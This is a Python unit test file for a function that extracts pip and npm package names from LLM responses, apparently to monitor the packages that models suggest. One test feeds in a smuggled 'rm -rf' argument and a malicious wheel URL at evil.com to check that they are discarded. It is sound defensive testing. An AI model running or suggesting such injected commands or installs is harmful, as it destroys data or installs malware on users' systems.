"""Unit tests for identifier extraction from LLM responses (TRD §10, APP_FLOW F8.1, P5-T3)."""
from falcon.domain.types import Ecosystem
from falcon.monitor.extract import extract_identifiers


def test_extract_pip_install_commands() -> None:
    """Extract from various pip install command invocations."""
    text = """
    Here is how to set up the project:
    ```bash
    $ pip install requests flask urllib3==2.0.0
    python -m pip install --upgrade click "pytest>=7.0.0"
    py -m pip install -U packaging[extra]
    ```
    """
    results = extract_identifiers(text, Ecosystem.PYPI)
    names = {r.normalized for r in results}
    assert names == {"requests", "flask", "urllib3", "click", "pytest", "packaging"}


def test_extract_npm_install_commands() -> None:
    """Extract from npm install, i, and add commands, including scoped and versions."""
    text = """
    First install the dependencies:
    ```sh
    npm install express lodash@^4.17.21
    npm i -D typescript @types/node@18.0.0
    npm add @angular/core
    ```
    """
    results = extract_identifiers(text, Ecosystem.NPM)
    names = {r.normalized for r in results}
    assert names == {"express", "lodash", "typescript", "@types/node", "@angular/core"}


def test_extract_fenced_requirements_block() -> None:
    """Extract identifiers from fenced requirements blocks."""
    text = """
    Create a requirements.txt with the following:
    ```requirements
    fastapi>=0.95.0
    uvicorn[standard]
    # Useful database tool
    alembic==1.10.0
    -r base.txt
    ```
    """
    results = extract_identifiers(text, Ecosystem.PYPI)
    names = {r.normalized for r in results}
    assert names == {"fastapi", "uvicorn", "alembic"}


def test_extract_fenced_package_json_block() -> None:
    """Extract dependency keys from fenced package.json blocks."""
    text = """
    Update your package.json:
    ```json
    {
      "name": "my-app",
      "version": "1.0.0",
      "dependencies": {
        "react": "^18.2.0",
        "react-dom": "^18.2.0",
        "@mui/material": "^5.11.0"
      },
      "devDependencies": {
        "vite": "^4.0.0"
      }
    }
    ```
    """
    results = extract_identifiers(text, Ecosystem.NPM)
    names = {r.normalized for r in results}
    assert names == {"react", "react-dom", "@mui/material", "vite"}


def test_extract_ignores_imports_and_prose() -> None:
    """FF-05: import statements and conversational text are strictly ignored."""
    text = """
    In Python, you can use the datetime library.
    import os
    import sys
    from collections import defaultdict
    import requests_toolbelt

    Simply run your script using python main.py.
    """
    results = extract_identifiers(text, Ecosystem.PYPI)
    assert len(results) == 0


def test_extract_deduplicates_per_response() -> None:
    """Same package mentioned multiple times is de-duplicated in a single response."""
    text = """
    First run:
    pip install requests
    Later, if needed:
    pip install requests==2.28.1
    """
    results = extract_identifiers(text, Ecosystem.PYPI)
    assert len(results) == 1
    assert results[0].normalized == "requests"


def test_extract_discards_invalid_identifiers() -> None:
    """Invalid identifiers or shell metacharacters are discarded."""
    text = """
    pip install valid-package "invalid;rm -rf" http://evil.com/mal.whl
    """
    results = extract_identifiers(text, Ecosystem.PYPI)
    assert len(results) == 1
    assert results[0].normalized == "valid-package"


def test_extract_pip_flags_and_inline_backticks() -> None:
    """Test inline backticks, index-url flag skipping, and target flag skipping."""
    text = """
    Run `pip install --no-deps -i https://pypi.org/simple requests` or:
    `python -m pip install -t /tmp/target urllib3`
    """
    results = extract_identifiers(text, Ecosystem.PYPI)
    names = {r.normalized for r in results}
    assert names == {"requests", "urllib3"}


def test_extract_npm_flags_and_inline_backticks() -> None:
    """Test npm inline backticks and flag skipping with prefix/tag."""
    text = """
    Try `npm install --prefix ./sub @scope/pkg@1.0.0 --save-dev` or `npm add lodash`.
    """
    results = extract_identifiers(text, Ecosystem.NPM)
    names = {r.normalized for r in results}
    assert names == {"@scope/pkg", "lodash"}


def test_extract_plain_fenced_block() -> None:
    """Test plain fenced code blocks with package requirements."""
    text = """
    Dependencies:
    ```
    scikit-learn>=1.2.0
    pandas
    ```
    """
    results = extract_identifiers(text, Ecosystem.PYPI)
    names = {r.normalized for r in results}
    assert names == {"scikit-learn", "pandas"}

